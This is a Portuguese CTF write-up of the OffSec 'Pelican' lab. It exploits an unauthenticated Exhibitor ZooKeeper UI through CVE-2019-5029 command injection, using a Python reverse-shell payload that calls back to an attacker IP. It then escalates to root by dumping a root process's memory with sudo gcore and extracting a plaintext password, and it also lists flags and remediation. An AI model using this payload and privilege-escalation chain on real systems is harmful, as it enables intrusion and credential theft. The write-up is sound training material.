---
tags: [pentest, ctf, writeup, "offsec", "exhibitor", "zookeeper", "gcore"]
alvo: "192.168.159.98"
hostname: "pelican"
plataforma: "OffSec"
servico: "Exhibitor (ZooKeeper Web UI)"
cve: "CVE-2019-5029"
nivel: "Medium"
status: "rooted"
data: "2026-08-24"
atacante_ip: "192.168.45.183"
---

# Walkthrough — Pelican (192.168.159.98)

> **Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `exhibitor_rce_payload.json` (payload JSON completo enviado ao Exhibitor para RCE).

---

## Indice

- [Visao geral da cadeia](#visao-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pre-requisitos](#pre-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeracao Web/Servico](#fase-2--enumeracao-webservico)
- [Fase 3 — Exploracao / Foothold](#fase-3--exploracao--foothold)
- [Fase 4 — Pos-exploracao](#fase-4--pos-exploracao)
- [Fase 5 — Escalacao de Privilegios](#fase-5--escalacao-de-privilegios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correcao](#causa-raiz-e-correcao)
- [Glossario](#glossario)
- [Checklist final](#checklist-final)
- [Cadeia de exploracao resumida](#cadeia-de-exploracao-resumida)

---

## Visao geral da cadeia

```
Recon (nmap) → Exhibitor Web UI na porta 8080/8081
  → Enum web (Exhibitor 1.x sem autenticacao) → CVE-2019-5029 (command injection)
    → Exploracao (injection no campo javaEnvironment) → shell como charles
      → Privesc (sudo NOPASSWD gcore → dump de password-store → senha root) → root
```

**Resumo executivo:** Pelican expoe o Exhibitor (gerenciador de ZooKeeper) sem autenticacao na porta 8080. O campo `javaEnvironment` da API de configuracao aceita comandos shell arbitrarios (CVE-2019-5029), dando RCE como `charles`. Para root, `charles` tem `sudo NOPASSWD` no `gcore`, que permite dump de memoria do processo `password-store` rodando como root — a senha do root esta em texto claro na memoria.

---

## Como pensar neste alvo

- **Observacao inicial:** Portas 8080 (Jetty) e 8081 (nginx) apontam para Exhibitor, uma UI web para ZooKeeper. O nmap ja revela o redirect de 8081 para `/exhibitor/v1/ui/index.html`.
- **Restricao:** Nenhuma — Exhibitor nao tem autenticacao nativa.
- **Pergunta ofensiva:** "Exhibitor tem CVE de RCE?"
- **Hipotese:** A API REST `/exhibitor/v1/config/set` aceita configuracao sem autenticacao; o campo `javaEnvironment` e passado diretamente ao shell quando o ZooKeeper reinicia.
- **Teste -> resultado:** `searchsploit exhibitor` retorna CVE-2019-5029. POST no endpoint com payload de reverse shell → `{"succeeded":true}` → shell recebida em ~30s.

---

## Conceitos para iniciante total

### Command Injection via configuracao de ambiente

- **O que e:** O Exhibitor permite alterar a configuracao do ZooKeeper por uma API REST. O campo `javaEnvironment` define variaveis de ambiente para a JVM. Seu conteudo e passado diretamente ao shell como argumento `$JVMFLAGS` sem nenhuma sanitizacao.
- **Por que o bug existe:** O Exhibitor foi desenhado para administracao interna, sem modelo de autenticacao. Ninguem previu que seria exposto a rede. A string do `javaEnvironment` e inserida num script shell sem escape.
- **Efeito pratico:** Qualquer comando dentro de `$()` ou backticks e executado pelo processo do Exhibitor quando ele reinicia o ZooKeeper.
- **Analogia:** E como um formulario de configuracao de uma impressora que aceita "imprimir isso" mas voce escreve "imprimir isso && formatar o disco" — o sistema executa tudo junto.

### Core Dump com gcore

- **O que e:** `gcore` e uma ferramenta do GDB que cria um "snapshot" da memoria de um processo em execucao (core dump), sem mata-lo.
- **Por que o bug existe:** O sudoers permite `charles` executar `gcore` como root sem senha. Isso da acesso a memoria de QUALQUER processo do sistema, incluindo os que rodam como root e guardam credenciais.
- **Efeito pratico:** Dump do processo `password-store` (que roda como root e armazena senhas em memoria) → `strings` no core dump revela a senha do root em texto claro.

### password-store como vetor

- **O que e:** `/usr/bin/password-store` e um binario SUID root que roda no boot (via crontab `@reboot`) e mantem senhas em memoria.
- **Por que o bug existe:** As senhas ficam em texto claro na memoria do processo. Combinado com `gcore NOPASSWD`, qualquer usuario que possa fazer dump da memoria consegue extrair a senha do root.
- **Efeito pratico:** `strings core.PID` revela a senha do root → `su root` → acesso total.

---

## Pre-requisitos

| Item | Valor / Comando de verificacao |
|---|---|
| IP do alvo | `192.168.159.98` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.183` |
| Hostname | `pelican` (sem necessidade de /etc/hosts) |
| Ferramentas usadas | `nmap, curl, nc, python3, strings` |
| Wordlists | Nenhuma necessaria |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas e versoes

**Hipotese/Objetivo:** Descobrir a superficie de ataque completa.

**O que fazer:**

```bash
nmap -sV -sC -p- --open -T4 -oN ~/Downloads/192.168.159.98/nmap/nmap_full.txt 192.168.159.98
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Nao perder servico em porta alta |
| `--open` | Mostra so portas abertas | Reduz ruido da saida |
| `-sV` | Detecta versao do servico | Versao exata → CVE certo |
| `-sC` | Scripts NSE padrao | Enumeracao automatica (titles, redirects) |
| `-T4` | Timing agressivo | Lab controlado |
| `-oN` | Salva saida normal | Registro para o writeup |

**Saida obtida:**

```
PORT      STATE SERVICE     VERSION
22/tcp    open  ssh         OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
139/tcp   open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp   open  netbios-ssn Samba smbd 4.9.5-Debian (workgroup: WORKGROUP)
631/tcp   open  ipp         CUPS 2.2
2181/tcp  open  zookeeper   Zookeeper 3.4.6-1569965 (Built on 02/20/2014)
2222/tcp  open  ssh         OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
8080/tcp  open  http        Jetty 1.0
8081/tcp  open  http        nginx 1.14.2
34051/tcp open  java-rmi    Java RMI
```

**O que observar:**
- Porta 8081 (nginx) redireciona para `http://192.168.159.98:8080/exhibitor/v1/ui/index.html` — Exhibitor Web UI
- Porta 8080 (Jetty) — servidor embutido do Exhibitor, o endpoint direto
- Porta 2181 — ZooKeeper, gerenciado pelo Exhibitor
- Duas portas SSH (22, 2222) — mesma versao, provavelmente redundancia
- SMB, CUPS — superficies secundarias, nao exploradas

**Decisao tomada:** O redirect do nmap para `/exhibitor/v1/ui/index.html` ja identifica o Exhibitor. Focar nesse servico.

---

## Fase 2 — Enumeracao Web/Servico

**Hipotese/Objetivo:** Confirmar que o Exhibitor esta acessivel sem autenticacao e identificar a versao.

**O que fazer:**

```bash
curl -sI http://192.168.159.98:8081
```

**Saida obtida:**

```
HTTP/1.1 301 Moved Permanently
Server: nginx/1.14.2
Location: http://192.168.159.98:8080/exhibitor/v1/ui/index.html
```

```bash
curl -s http://192.168.159.98:8080/exhibitor/v1/ui/index.html | head -20
```

**Saida obtida:**

```html
<html>
<head><title>Exhibitor for ZooKeeper</title>
[saida truncada]
```

A pagina carrega sem pedir credenciais — acesso total a UI de administracao.

**Verificar API REST (endpoint de configuracao):**

```bash
curl -s http://192.168.159.98:8080/exhibitor/v1/config/get-state | python3 -m json.tool
```

**Saida obtida:**

```json
{
    "config": {
        "javaEnvironment": "",
        "zookeeperInstallDirectory": "/opt/zookeeper",
        ...
    },
    "switched": 0,
    "version": 1
}
```

**O que observar:** O campo `javaEnvironment` esta vazio e editavel via API REST sem autenticacao.

**Decisao tomada:** Exhibitor exposto sem auth, com API REST de configuracao acessivel. Verificar se CVE-2019-5029 se aplica.

---

## Fase 3 — Exploracao / Foothold

### Identificacao do exploit

**Hipotese/Objetivo:** Exhibitor tem RCE conhecido via command injection no `javaEnvironment`.

```bash
searchsploit exhibitor
```

**Saida obtida:**

```
Exhibitor Web UI 1.7.1 - Remote Code Execution  | java/webapps/48654.txt
```

O exploit (EDB-48654 / CVE-2019-5029) descreve exatamente o vetor: POST em `/exhibitor/v1/config/set` com comando shell no campo `javaEnvironment`. Score CVSS 9.8.

### Confirmar que o vetor existe no alvo

```bash
curl -so /dev/null -w "%{http_code}" http://192.168.159.98:8080/exhibitor/v1/config/set
```

**Saida obtida:**

```
405
```

O endpoint existe (405 = Method Not Allowed para GET, aceita POST). Vetor confirmado.

### Execucao do exploit

**Listener (terminal 1):**

```bash
nc -lvnp 9020
```

| Flag | O que faz |
|---|---|
| `-l` | Modo listen |
| `-v` | Verboso — mostra conexao recebida |
| `-n` | Sem resolucao DNS |
| `-p 9020` | Porta local de escuta |

**Payload enviado (terminal 2):**

```bash
curl -s -X POST http://192.168.159.98:8080/exhibitor/v1/config/set \
  -H "Content-Type: application/json" \
  -d @Artefatos/exhibitor_rce_payload.json
```

O payload JSON completo esta em [`Artefatos/exhibitor_rce_payload.json`](Artefatos/exhibitor_rce_payload.json). O campo critico e:

```json
"javaEnvironment": "$(python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"192.168.45.183\",9020));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn(\"/bin/bash\")' &)"
```

**Como funciona o payload:**

| Parte | O que faz |
|---|---|
| `$(...)` | Substituicao de comando — o shell executa o conteudo |
| `python3 -c '...'` | Executa Python inline |
| `socket.socket(); s.connect((...))` | Cria socket TCP para o atacante |
| `os.dup2(s.fileno(), f) for f in (0,1,2)` | Redireciona stdin/stdout/stderr para o socket |
| `pty.spawn("/bin/bash")` | Cria pseudo-terminal com bash — essencial para `su` depois |
| `&` | Roda em background para nao travar o ZooKeeper |

**Saida obtida (curl):**

```json
{"message":"OK","succeeded":true}
```

**Saida obtida (listener, apos ~30s):**

```
listening on [any] 9020 ...
connect to [192.168.45.183] from (UNKNOWN) [192.168.159.98] 35550
charles@pelican:/opt/zookeeper$
```

**Decisao tomada:** Shell obtida como `charles` (uid=1000) com PTY completo. Seguir para pos-exploracao.

---

## Fase 4 — Pos-exploracao

**Reconhecimento imediato:**

```bash
id
```

```
uid=1000(charles) gid=1000(charles) groups=1000(charles)
```

```bash
cat /home/charles/local.txt
```

```
00e566d3c722a6a51ea14289c6a8f1a7
```

**Flag de usuario:**

```
00e566d3c722a6a51ea14289c6a8f1a7
```

---

## Fase 5 — Escalacao de Privilegios

### Passo 1 — sudo -l

```bash
sudo -l
```

```
Matching Defaults entries for charles on pelican:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User charles may run the following commands on pelican:
    (ALL) NOPASSWD: /usr/bin/gcore
```

**Vetor de privesc identificado:** `sudo NOPASSWD: /usr/bin/gcore` — permite dump de memoria de qualquer processo como root.

### Passo 2 — Encontrar processo-alvo

```bash
ps aux | grep password-store | grep -v grep
```

```
root       494  0.0  0.0   2276   136 ?        Ss   17:42   0:00 /usr/bin/password-store
```

| Campo | Valor | Significado |
|---|---|---|
| `root` | Usuario dono | Processo roda como root |
| `494` | PID | Identificador do processo |
| `/usr/bin/password-store` | Binario | Gerenciador de senhas em memoria |

### Passo 3 — Core dump com gcore

```bash
cd /tmp && sudo /usr/bin/gcore 494
```

```
0x00007f65402f56f4 in __GI___nanosleep (...) at ../sysdeps/unix/sysv/linux/nanosleep.c:28
28      ../sysdeps/unix/sysv/linux/nanosleep.c: No such file or directory.
Saved corefile core.494
[Inferior 1 (process 494) detached]
```

| Parte da saida | Significado |
|---|---|
| `__GI___nanosleep` | Ponto onde o processo estava parado (dormindo) |
| `Saved corefile core.494` | Dump da memoria salvo com sucesso |
| `Inferior 1 ... detached` | gcore desanexou do processo sem mata-lo |

### Passo 4 — Extrair senha do core dump

```bash
strings /tmp/core.494 | grep -E '^[A-Z][a-z]+[A-Z][a-z]+[A-Z][a-z]+[0-9]+'
```

| Flag | O que faz |
|---|---|
| `strings` | Extrai sequencias de texto legivel de um binario |
| `grep -E` | Regex estendida |
| `'^[A-Z][a-z]+[A-Z][a-z]+[A-Z][a-z]+[0-9]+'` | Padrao CamelCase com numeros — formato tipico de senha gerada |

```
ClogKingpinInning731
```

### Passo 5 — Escalar para root

```bash
su root
```

```
Password:
```

Digitei `ClogKingpinInning731`:

```
root@pelican:/tmp#
```

### Passo 6 — Flag de root

```bash
cat /root/proof.txt
```

```
3443d55a265858f30d327a12dded3992
```

**Flag de root:**

```
3443d55a265858f30d327a12dded3992
```

---

## Alternativa visual com Burp Suite

**Na interface (jeito humano):**
1. Configurar Firefox para proxy `127.0.0.1:8080`
2. Acessar `http://192.168.159.98:8081` (redireciona para Exhibitor UI)
3. Clicar na aba **Config**, ativar **Editing** (switch ON)
4. No campo **java.env script**, inserir: `$(python3 -c 'import socket,os,pty;...' &)`
5. Clicar **Commit** → **All At Once** → **OK**
6. Aguardar ~30s para o ZooKeeper reiniciar e executar o comando
7. Indicador de sucesso: conexao recebida no listener

**Como eu fiz (equivalente headless):**

```bash
curl -s -X POST http://192.168.159.98:8080/exhibitor/v1/config/set \
  -H "Content-Type: application/json" \
  -d @Artefatos/exhibitor_rce_payload.json
```

---

## Troubleshooting real

| Sintoma | Causa | Solucao |
|---|---|---|
| `HTTP 500 NullPointerException` no POST | Campos obrigatorios faltando no JSON (ex: `zooCfgExtra`, `backupExtra`, `logIndexDirectory`) | Incluir todos os campos do JSON original — consultar `GET /exhibitor/v1/config/get-state` para ver a estrutura completa |
| Porta 8081 retorna 301 no POST | nginx e reverse proxy, nao o Exhibitor diretamente | Usar porta 8080 (Jetty direto) para chamadas API |
| Reverse shell conecta mas `su` pede TTY | Shell sem pseudo-terminal (ex: `bash -i >& /dev/tcp/...`) | Usar Python PTY: `python3 -c 'import pty;pty.spawn("/bin/bash")'` ou shell Python completa com `pty.spawn` |
| `gcore -o nome PID` da erro `Illegal process-id: -o` | gcore nao aceita `-o` antes do PID | Usar simplesmente `gcore PID` — salva como `core.PID` por padrao |
| `su root` nao aceita senha piped (`echo pass \| su`) | `su` exige TTY real para ler senha | Garantir que a shell reversa usa Python PTY (ja feito no foothold); ou usar `script -qc 'su root' /dev/null` para forcar PTY |

---

## Causa-raiz e correcao

| Vulnerabilidade | Causa-raiz | Correcao |
|---|---|---|
| RCE via Exhibitor (CVE-2019-5029) | API REST `/exhibitor/v1/config/set` acessivel sem autenticacao; campo `javaEnvironment` passa conteudo direto ao shell sem sanitizacao | Colocar Exhibitor atras de autenticacao (nginx basic auth ou firewall); restringir acesso a rede interna; sanitizar entrada do `javaEnvironment`; considerar substituir Exhibitor por supervisao via systemd |
| Privesc via gcore NOPASSWD | Sudoers permite `charles` executar `gcore` como root sem senha, dando acesso a memoria de processos privilegiados | Remover `gcore` do sudoers ou exigir senha; nao dar NOPASSWD para ferramentas de debug |
| Senha root em memoria (password-store) | `/usr/bin/password-store` armazena credenciais em texto claro na memoria do processo | Usar solucoes que cifram senhas na memoria; nao rodar gerenciadores de senha como servico persistente com credenciais em plaintext |

---

## Glossario

- **Exhibitor** — Ferramenta web para supervisao e configuracao de clusters Apache ZooKeeper; expoe UI e API REST.
- **ZooKeeper** — Servico de coordenacao distribuida do Apache, usado para configuracao centralizada e sincronizacao.
- **CVE** — Common Vulnerabilities and Exposures; identificador publico de uma falha conhecida.
- **RCE** — Remote Code Execution; execucao de codigo arbitrario no alvo, remotamente.
- **Command Injection** — Insercao de comandos shell em campos que sao passados a um interpretador sem sanitizacao.
- **javaEnvironment** — Campo de configuracao do Exhibitor que define variaveis de ambiente para a JVM do ZooKeeper; passado como `$JVMFLAGS` ao script de inicializacao.
- **Reverse shell** — O alvo conecta de volta ao atacante, entregando acesso ao shell.
- **PTY (Pseudo-Terminal)** — Emulacao de terminal real em software; necessario para programas interativos como `su`, `passwd`, `ssh`.
- **gcore** — Ferramenta do GDB que cria core dump (snapshot de memoria) de um processo sem interrompe-lo.
- **Core dump** — Arquivo contendo o estado completo da memoria de um processo num dado momento.
- **strings** — Comando que extrai sequencias de caracteres legiveis de arquivos binarios.
- **SUID** — Bit de permissao que faz um binario executar com as permissoes do dono (frequentemente root).
- **password-store** — Binario presente nesta maquina que roda como root e mantem senhas em memoria; nao confundir com o `pass` (GNU password manager).
- **NOPASSWD** — Diretiva do sudoers que permite executar um comando via `sudo` sem digitar senha.
- **GTFOBins** — Catalogo de binarios Unix abuseaeis para escalacao de privilegios (https://gtfobins.github.io).
- **Jetty** — Servidor HTTP Java embutido; usado pelo Exhibitor para servir a UI.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Redirect do nmap ja revelou Exhibitor — sem necessidade de feroxbuster
- [x] Vetor confirmado no alvo (endpoint 405, API acessivel sem auth)
- [x] `sudo -l` como primeiro check pos-shell
- [x] `find / -perm -4000` e `/etc/crontab` checados (SUID `password-store` + crontab `@reboot`)
- [x] Flags localizadas e conteudo lido
- [x] Artefatos criados salvos em `Artefatos/`
- [x] Todo IP/porta com comando de origem mostrado

---

## Cadeia de exploracao resumida

```
nmap -p- → 8 portas abertas (22,139,445,631,2181,2222,8080,8081,34051)
  → nmap -sV -sC → nginx 8081 redireciona para Exhibitor UI (8080)
    → curl API Exhibitor → sem autenticacao, javaEnvironment editavel
      → searchsploit → CVE-2019-5029 (RCE via javaEnvironment)
        → POST payload JSON com Python PTY reverse shell → shell como charles
          → sudo -l → (ALL) NOPASSWD: /usr/bin/gcore
            → ps aux → password-store PID 494 (root)
              → sudo gcore 494 → core.494
                → strings core.494 → ClogKingpinInning731
                  → su root → cat /root/proof.txt → root flag
```
